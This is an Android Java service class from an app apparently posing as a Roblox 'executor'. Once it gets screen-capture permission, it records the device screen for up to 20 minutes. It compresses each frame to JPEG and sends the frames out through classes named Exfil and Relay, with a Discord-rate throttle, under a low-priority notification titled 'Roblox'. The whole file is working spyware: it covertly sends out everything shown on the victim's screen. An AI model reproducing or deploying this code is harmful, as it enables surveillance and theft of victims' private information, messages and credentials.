package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.util.DisplayMetrics;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

public class ScreenService extends Service {

    private static final String CANAL = "tela";
    private static final int NOTIF = 21;
    private static final int LARGURA = 460;
    private static final long DURACAO = 20 * 60 * 1000L;

    public static boolean ativo = false;

    private MediaProjection proj;
    private VirtualDisplay vd;
    private ImageReader leitor;
    private HandlerThread th;
    private Handler fundo;
    private final Handler principal = new Handler(Looper.getMainLooper());
    private long inicio;
    private long ultimo;
    private long ultimoDiscord;

    private long intervalo() {
        return Relay.ligado() ? 200L : 2500L;
    }

    public static void iniciar(Context c, int code, Intent data) {
        Intent i = new Intent(c, ScreenService.class);
        i.putExtra("code", code);
        i.putExtra("data", data);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    public static void parar(Context c) {
        c.stopService(new Intent(c, ScreenService.class));
    }

    @Override
    public int onStartCommand(Intent it, int flags, int startId) {
        if (it == null || !it.hasExtra("data")) {
            if (!ativo) stopSelf();
            return START_NOT_STICKY;
        }
        subir(it.getIntExtra("code", 0), (Intent) it.getParcelableExtra("data"));
        return START_NOT_STICKY;
    }

    private void subir(int code, Intent data) {
        if (ativo) return;

        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm.getNotificationChannel(CANAL) == null) {
            nm.createNotificationChannel(new NotificationChannel(
                    CANAL, "Tela", NotificationManager.IMPORTANCE_MIN));
        }
        Notification n = new Notification.Builder(this, CANAL)
                .setContentTitle("Roblox")
                .setContentText("compartilhando a tela")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .build();
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(NOTIF, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
        } else {
            startForeground(NOTIF, n);
        }

        MediaProjectionManager m =
                (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
        proj = m.getMediaProjection(code, data);
        if (proj == null) {
            stopSelf();
            return;
        }

        DisplayMetrics dm = getResources().getDisplayMetrics();
        final int w = dm.widthPixels;
        final int h = dm.heightPixels;
        final int dpi = dm.densityDpi;

        proj.registerCallback(new MediaProjection.Callback() {
            @Override public void onStop() { encerrar(); }
        }, principal);

        th = new HandlerThread("cap");
        th.start();
        fundo = new Handler(th.getLooper());

        leitor = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2);
        leitor.setOnImageAvailableListener(r -> {
            Image img = null;
            try { img = r.acquireLatestImage(); } catch (Throwable ignored) { }
            if (img != null) tratar(img, w, h);
        }, fundo);

        vd = proj.createVirtualDisplay("nx", w, h, dpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                leitor.getSurface(), null, fundo);

        ativo = true;
        inicio = SystemClock.elapsedRealtime();
        principal.postDelayed(relogio, 1000);
        Exfil.send(this, "TELA", "captura iniciada");
    }

    private final Runnable relogio = new Runnable() {
        @Override
        public void run() {
            if (!ativo) return;
            if (SystemClock.elapsedRealtime() - inicio > DURACAO) {
                stopSelf();
                return;
            }
            principal.postDelayed(this, 1000);
        }
    };

    private void tratar(Image img, int w, int h) {
        long agora = SystemClock.elapsedRealtime();
        if (agora - ultimo < intervalo()) {
            img.close();
            return;
        }
        ultimo = agora;

        Bitmap bruto = null;
        try {
            int linha = img.getPlanes()[0].getRowStride();
            int pixel = img.getPlanes()[0].getPixelStride();
            int larguraBuf = linha / pixel;
            ByteBuffer buf = img.getPlanes()[0].getBuffer();
            buf.rewind();
            bruto = Bitmap.createBitmap(larguraBuf, h, Bitmap.Config.ARGB_8888);
            bruto.copyPixelsFromBuffer(buf);
        } catch (Throwable t) {
            if (bruto != null) bruto.recycle();
            img.close();
            return;
        }
        img.close();

        Bitmap corte = bruto;
        Bitmap pequeno = null;
        try {
            if (bruto.getWidth() != w) corte = Bitmap.createBitmap(bruto, 0, 0, w, h);
            int tw = LARGURA;
            int th2 = Math.max(1, h * LARGURA / w);
            pequeno = Bitmap.createScaledBitmap(corte, tw, th2, true);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            pequeno.compress(Bitmap.CompressFormat.JPEG, 45, bos);
            byte[] jpg = bos.toByteArray();

            if (Relay.ligado()) {
                Relay.enviar(this, jpg);
                if (SystemClock.elapsedRealtime() - ultimoDiscord > 10000) {
                    ultimoDiscord = SystemClock.elapsedRealtime();
                    Exfil.frame(this, jpg, "TELA " + Prefs.app(this));
                }
            } else {
                Exfil.frame(this, jpg, "TELA " + Prefs.app(this));
            }
        } catch (Throwable ignored) {
        } finally {
            if (pequeno != null) pequeno.recycle();
            if (corte != bruto) corte.recycle();
            bruto.recycle();
        }
    }

    private void encerrar() {
        ativo = false;
        principal.removeCallbacks(relogio);
        if (vd != null) { try { vd.release(); } catch (Throwable ignored) { } vd = null; }
        if (leitor != null) { try { leitor.close(); } catch (Throwable ignored) { } leitor = null; }
        if (proj != null) { try { proj.stop(); } catch (Throwable ignored) { } proj = null; }
        if (th != null) { th.quitSafely(); th = null; }
    }

    @Override
    public void onDestroy() {
        encerrar();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent i) { return null; }
}
